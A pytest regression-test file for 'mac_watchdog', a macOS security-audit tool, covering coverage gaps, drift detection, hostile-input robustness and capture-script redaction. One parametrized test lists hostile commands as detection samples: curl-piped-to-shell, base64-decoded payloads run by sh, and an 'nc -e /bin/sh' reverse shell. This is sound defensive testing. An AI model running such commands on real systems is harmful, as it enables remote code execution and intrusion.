"""Regression tests for the Dec 25 2026 finishing pass.

Each test pins a defect that was reproduced before it was fixed: false-clean
paths, evasion/correlation gaps, hostile-input hangs and crashes, drift
detection that one bad file could switch off, and capture-script leaks.
"""
from __future__ import annotations

import json
import os
import re
import subprocess
import sys
import time
from pathlib import Path

import pytest

from mac_watchdog import core, scoring
from mac_watchdog.cli import main

REPO_ROOT = Path(__file__).resolve().parents[1]
CAPTURE_SCRIPT = REPO_ROOT / "scripts" / "capture_macos_fixture.sh"
OK = {"status": "ok"}


def _full_coverage(**overrides):
    cov = {
        "platform": dict(OK),
        "ps": dict(OK),
        "lsof": dict(OK),
        "cron": dict(OK),
        "launch_items": [{"target": "/u/LaunchAgents", "status": "ok"}],
        "tcc": [{"target": "/u/TCC.db", "status": "ok"}],
    }
    cov.update(overrides)
    return cov


def _deny_scandir(monkeypatch, denied: Path):
    real = os.scandir

    def fake(path=".", *args, **kwargs):
        if os.fspath(path) == str(denied):
            raise PermissionError(13, "Permission denied", str(path))
        return real(path, *args, **kwargs)

    monkeypatch.setattr(os, "scandir", fake)


# --- No-False-Clean ---------------------------------------------------------


def test_unreadable_launch_directory_is_denied_not_clean(tmp_path, monkeypatch):
    daemons = tmp_path / "LaunchDaemons"
    daemons.mkdir()
    (daemons / "hidden.plist").write_text("x", encoding="utf-8")
    _deny_scandir(monkeypatch, daemons)

    _, coverage = core.collect_launch_items(home=tmp_path)

    status = {c["target"]: c["status"] for c in coverage}
    assert status[str(daemons)] == "denied"


@pytest.mark.parametrize("missing", ["platform", "ps", "lsof", "cron", "launch_items", "tcc"])
def test_coverage_missing_a_probe_is_incomplete(missing):
    cov = _full_coverage()
    del cov[missing]
    count, gaps = core._count_incomplete(cov)
    assert count == 1 and gaps[0].startswith(missing)


@pytest.mark.parametrize(
    "coverage",
    [
        {},
        {"platform": "ok"},
        _full_coverage(launch_items={"status": "error"}),
        _full_coverage(tcc=[]),
        _full_coverage(tcc=["ok"]),
    ],
)
def test_malformed_coverage_fails_closed_without_crashing(coverage):
    count, _ = core._count_incomplete(coverage)
    assert count >= 1


def _write_bundle(root: Path, coverage: dict, probes: dict[str, str]) -> Path:
    import hashlib

    (root / "probes").mkdir(parents=True)
    files = []
    for name, text in probes.items():
        data = text.encode("utf-8")
        (root / "probes" / name).write_bytes(data)
        files.append({"path": f"probes/{name}", "sha256": hashlib.sha256(data).hexdigest()})
    manifest = {"schema_version": 1, "coverage": coverage, "files": files}
    (root / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
    return root


ALL_PROBES = {
    "lsof_tcp.txt": "",
    "ps.txt": "",
    "crontab.txt": "",
    "launch_items.json": "[]",
    "tcc_grants.json": "[]",
}


def test_replay_bundle_with_all_probes_can_be_clean(tmp_path):
    bundle = _write_bundle(tmp_path / "b", _full_coverage(), ALL_PROBES)
    assert core.audit_from_capture(bundle)["incomplete_count"] == 0


@pytest.mark.parametrize("dropped", sorted(ALL_PROBES))
def test_replay_bundle_missing_a_probe_file_is_not_clean(tmp_path, dropped):
    probes = {k: v for k, v in ALL_PROBES.items() if k != dropped}
    bundle = _write_bundle(tmp_path / "b", _full_coverage(), probes)
    report = core.audit_from_capture(bundle)
    assert report["incomplete_count"] >= 1
    assert report["verdict"]["exit_code"] == scoring.EXIT_INCOMPLETE


def test_replay_item_with_null_args_does_not_crash(tmp_path):
    probes = dict(ALL_PROBES)
    probes["launch_items.json"] = json.dumps(
        [{"label": "a", "program": "/opt/a", "args": None, "path": "/u/LaunchAgents/a.plist"}]
    )
    bundle = _write_bundle(tmp_path / "b", _full_coverage(), probes)
    assert core.audit_from_capture(bundle)["source_mode"] == "offline_capture"


def test_partial_lsof_and_ps_output_is_kept_and_flagged(monkeypatch):
    lsof_out = "bash 501 u 3u IPv4 0x1 0t0 TCP 10.0.0.2:5->203.0.113.9:4444 (ESTABLISHED)\n"

    def fake(cmd, *args, **kwargs):
        tool = cmd[0].rsplit("/", 1)[-1]
        if tool == "lsof":
            return core.ProbeResult(tool, "error", stdout=lsof_out, reason="lsof: WARNING")
        if tool == "ps":
            return core.ProbeResult(tool, "error", stdout="501 /bin/bash\n", reason="x")
        return core.ProbeResult(tool, "ok")

    monkeypatch.setattr(core, "run_status", fake)
    monkeypatch.setattr(core, "collect_tcc_grants", lambda **_: ([], []))
    monkeypatch.setattr(core, "collect_launch_items", lambda **_: ([], []))

    report = core.audit()

    assert any(f["severity"] == "high" for f in report["findings"])
    assert any(g.startswith("lsof") for g in report["incomplete_gaps"])
    assert any(g.startswith("ps") for g in report["incomplete_gaps"])


# --- Correlation ------------------------------------------------------------


@pytest.mark.parametrize(
    "path",
    [
        "/Users/j/Library/Application Support/x/agent",
        "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
    ],
)
def test_process_paths_with_spaces_still_correlate(path):
    items = [{"label": "a", "program": path, "args": [path]}]
    rows = [{"pid": 5, "command": "agent"}]
    out = core.correlate_entities(items, rows, {5: path}, [])
    assert len(out) == 1
    assert set(out[0]["sources"]) == {"launchd", "network"}


def test_correlation_sees_unusual_path_behind_a_space_in_username():
    path = "/Users/John Smith/Downloads/evil"
    items = [{"label": "a", "program": path, "args": [path]}]
    out = core.correlate_entities(items, [{"pid": 5, "command": "evil"}], {5: path}, [])
    assert out and "unusual_path" in out[0]["signals"]


# --- Inline command analysis: semantics and worst-case time -----------------


@pytest.mark.parametrize(
    "command",
    [
        "curl https://x.invalid/a | sh",
        "curl https://x.invalid/a|bash",
        "curl x | grep -v y | zsh",
        "curl x |\n sh",
        "curl x || sh",
        "curl x | \\\n sh",
        "curl x \\\n | sh",
        "curl x | sudo bash",
        "curl x | sudo -E /bin/sh",
        "curl x | /usr/bin/env python3",
        "wget -qO- x | osascript",
        "curl x; cat y | sh",
        'bash -c "$(curl x)"',
        "echo aGk= | base64 --decode | sh",
        "base64 -d payload",
        "nc 203.0.113.9 4444 -e /bin/sh",
        "python -c 'import socket; s=socket.socket(); s.connect((h,p))'",
    ],
)
def test_dangerous_inline_commands_stay_high(command):
    assert core._analyze_inline_command(command)[0] == "high"


@pytest.mark.parametrize(
    "command",
    [
        "curl https://x.invalid/health",
        "curl x | grep sh",
        "curl x | shasum -a 256",
        "curl x\necho done | sh",
        "cat notes | sh",
        "nc -z host 80\necho -e hi",
        "echo base64\necho -d",
    ],
)
def test_benign_inline_commands_are_not_high(command):
    assert core._analyze_inline_command(command)[0] != "high"


@pytest.mark.parametrize(
    "command",
    [
        "curl x " + ("|" + " " * 20) * 6,
        "curl x " + "| " * 100_000,
        "base64 " * 100_000,
        "nc " * 100_000,
        "socket.socket " * 50_000,
        "1" * 200_000,
        "curl " * 100_000 + "|",
    ],
    ids=["pipe-space", "many-pipes", "base64", "nc", "socket", "digits", "many-curl"],
)
def test_hostile_inline_commands_finish_quickly(command):
    start = time.monotonic()
    core._analyze_inline_command(command)
    assert time.monotonic() - start < 5.0


# --- Baseline drift cannot be switched off ----------------------------------


def _report(items, dir_status="ok", grants=(), tcc=None):
    return {
        "coverage": _full_coverage(
            launch_items=[{"target": "/u/LaunchAgents", "status": dir_status}],
            tcc=tcc or [{"target": "/u/TCC.db", "status": "ok"}],
        ),
        "launch_items": list(items),
        "tcc_grants": list(grants),
        "cron": [],
    }


def _item(name, directory="/u/LaunchAgents", **extra):
    return {"label": name, "path": f"{directory}/{name}.plist", "program": f"/opt/{name}", **extra}


def test_one_malformed_plist_does_not_disable_launch_drift():
    junk = _item("junk", parse_error=True)
    old = _report([_item("a")])
    new = _report([_item("a"), _item("evil"), junk], dir_status="partial")

    d = core.diff_baseline(old, new)

    assert ["evil", "/opt/evil"] in d["new_launch_items"]
    assert not d["skipped_comparisons"]


def test_unlistable_directory_yields_no_phantom_removals():
    old = _report([_item("a")])
    new = _report([], dir_status="denied")

    d = core.diff_baseline(old, new)

    assert d["removed_launch_items"] == []
    assert d["skipped_comparisons"] == ["launch_items [/u/LaunchAgents]"]


def test_denied_system_tcc_db_does_not_hide_user_db_drift():
    tcc = [
        {"target": "/u/TCC.db", "status": "ok"},
        {"target": "/sys/TCC.db", "status": "denied"},
    ]
    grant = {"service": "Screen Recording", "client": "com.new", "db": "/u/TCC.db"}
    old = _report([], tcc=tcc)
    new = _report([], grants=[grant], tcc=tcc)

    d = core.diff_baseline(old, new)

    assert d["new_tcc_grants"] == [["Screen Recording", "com.new"]]
    assert d["skipped_comparisons"] == ["tcc [/sys/TCC.db]"]


def test_partial_tcc_db_reports_additions_but_not_removals():
    old = _report([], grants=[{"service": "Camera", "client": "old", "db": "/u/TCC.db"}])
    new = _report(
        [],
        grants=[{"service": "Camera", "client": "new", "db": "/u/TCC.db"}],
        tcc=[{"target": "/u/TCC.db", "status": "partial"}],
    )

    d = core.diff_baseline(old, new)

    assert d["new_tcc_grants"] == [["Camera", "new"]]
    assert d["removed_tcc_grants"] == []
    assert d["skipped_comparisons"] == ["tcc [/u/TCC.db]"]


# --- Hostile input never produces a traceback -------------------------------


def test_markdown_with_lone_surrogate_is_printable():
    md = core.markdown(
        {
            "findings": [{"severity": "low", "title": "a\ud800b", "evidence": "\udcff"}],
            "incomplete_gaps": [],
        }
    )
    md.encode("utf-8")


@pytest.mark.parametrize(
    "payload",
    ['{"a":' * 100_000 + "1" + "}" * 100_000, '{"a": ' + "9" * 10_000 + "}"],
    ids=["deep-nesting", "huge-integer"],
)
def test_hostile_baseline_json_is_a_usage_error(tmp_path, payload, capsys):
    baseline = tmp_path / "baseline.json"
    baseline.write_text(payload, encoding="utf-8")
    assert main(["--baseline", str(baseline)]) == scoring.EXIT_USAGE_OR_INPUT_ERROR
    assert "mac-watchdog: error:" in capsys.readouterr().err


def test_deeply_nested_bundle_probe_is_a_usage_error(tmp_path, capsys):
    probes = dict(ALL_PROBES)
    probes["launch_items.json"] = "[" * 200_000 + "]" * 200_000
    bundle = _write_bundle(tmp_path / "b", _full_coverage(), probes)
    assert main(["--replay", str(bundle)]) == scoring.EXIT_USAGE_OR_INPUT_ERROR


# --- Honest labelling -------------------------------------------------------


def test_backend_label_does_not_claim_the_binary_is_verified():
    out = scoring.eval_verdict_with_kernel(0, 0, 0)
    assert out["kernel_backend"] in ("rust_kernel", "python_mirror")


def test_reports_disclose_that_live_mode_skips_signature_checks():
    assert any("signature" in s and "live" in s for s in core.KNOWN_BLIND_SPOTS)


# --- macOS capture script (its embedded Python, run off-macOS) ---------------


def _run_capture_python(tmp_path: Path, prelude: str = "") -> Path:
    body = re.search(r"<<'PYEOF'\n(.*?)\nPYEOF", CAPTURE_SCRIPT.read_text("utf-8"), re.S).group(1)
    script = tmp_path / "capture_body.py"
    script.write_text(prelude + body, encoding="utf-8")
    out = tmp_path / "bundle"
    (out / "probes").mkdir(parents=True)
    subprocess.run(
        [sys.executable, "-I", str(script), str(out), "1"],
        check=True,
        capture_output=True,
        timeout=60,
        env={"HOME": str(tmp_path / "home"), "USER": "zzcaptureuser", "PATH": "/usr/bin:/bin"},
    )
    return out


def _seed_agent(tmp_path: Path, label: str, args: list[str]) -> Path:
    import plistlib

    agents = tmp_path / "home" / "Library" / "LaunchAgents"
    agents.mkdir(parents=True)
    (agents / "a.plist").write_bytes(plistlib.dumps({"Label": label, "ProgramArguments": args}))
    return agents


def test_capture_redacts_username_and_all_rfc1918_ranges(tmp_path):
    _seed_agent(
        tmp_path,
        "com.zzcaptureuser.agent",
        ["/opt/a", "172.16.5.9", "172.31.255.1", "10.1.2.3", "192.168.7.8", "172.32.0.1"],
    )
    out = _run_capture_python(tmp_path)
    text = (out / "probes" / "launch_items.json").read_text("utf-8")

    for leaked in ("zzcaptureuser", "172.16.5.9", "172.31.255.1", "10.1.2.3", "192.168.7.8"):
        assert leaked not in text
    assert "172.32.0.1" in text  # public address, must not be rewritten
    assert core.audit_from_capture(out)["source_mode"] == "offline_capture"


def test_capture_marks_unreadable_launch_directory_denied(tmp_path):
    agents = _seed_agent(tmp_path, "a", ["/opt/a"])
    prelude = (
        "import os\n_real = os.scandir\n"
        "def _deny(path='.', *a, **k):\n"
        f"    if os.fspath(path) == {str(agents)!r}:\n"
        "        raise PermissionError(13, 'denied', str(path))\n"
        "    return _real(path, *a, **k)\n"
        "os.scandir = _deny\n"
    )
    out = _run_capture_python(tmp_path, prelude)
    manifest = json.loads((out / "manifest.json").read_text("utf-8"))
    first = manifest["coverage"]["launch_items"][0]
    assert first["status"] == "denied"


def test_capture_redacts_paths_inside_error_text(tmp_path):
    _seed_agent(tmp_path, "a", ["/opt/a"])
    prelude = (
        "import plistlib\n"
        "def _boom(*a, **k):\n"
        "    raise ValueError('bad file /Users/zzcaptureuser/secret.plist')\n"
        "plistlib.loads = _boom\n"
    )
    out = _run_capture_python(tmp_path, prelude)
    text = (out / "probes" / "launch_items.json").read_text("utf-8")
    assert "bad file" in text and "zzcaptureuser" not in text


def test_truncated_probe_output_is_partial(monkeypatch):
    monkeypatch.setattr(core, "MAX_PROBE_OUTPUT_BYTES", 4)
    result = core.run_status(["/bin/ps", "-axo", "pid=,comm="])
    assert (result.status, result.reason) == ("partial", "output truncated")


@pytest.mark.parametrize("command", ["a'" * 100_000, "> " * 100_000], ids=["quotes", "redirects"])
def test_hostile_quoting_and_redirects_finish_quickly(command):
    start = time.monotonic()
    core._analyze_inline_command(command)
    assert time.monotonic() - start < 5.0


def test_capture_dry_run_names_only_commands_it_runs(tmp_path):
    script = Path(__file__).resolve().parents[1] / "scripts" / "capture_macos_fixture.sh"
    out = subprocess.run(
        ["bash", str(script), "--out", str(tmp_path / "bundle"), "--dry-run"],
        capture_output=True, text=True, check=True, timeout=30,
    ).stdout
    executed = set(re.findall(r'run_cmd\(\s*\["(/[^"]+)"', script.read_text("utf-8")))
    announced = set(re.findall(r"(/usr/(?:s?bin)/\w+|/bin/\w+)", out))
    assert executed and announced == executed
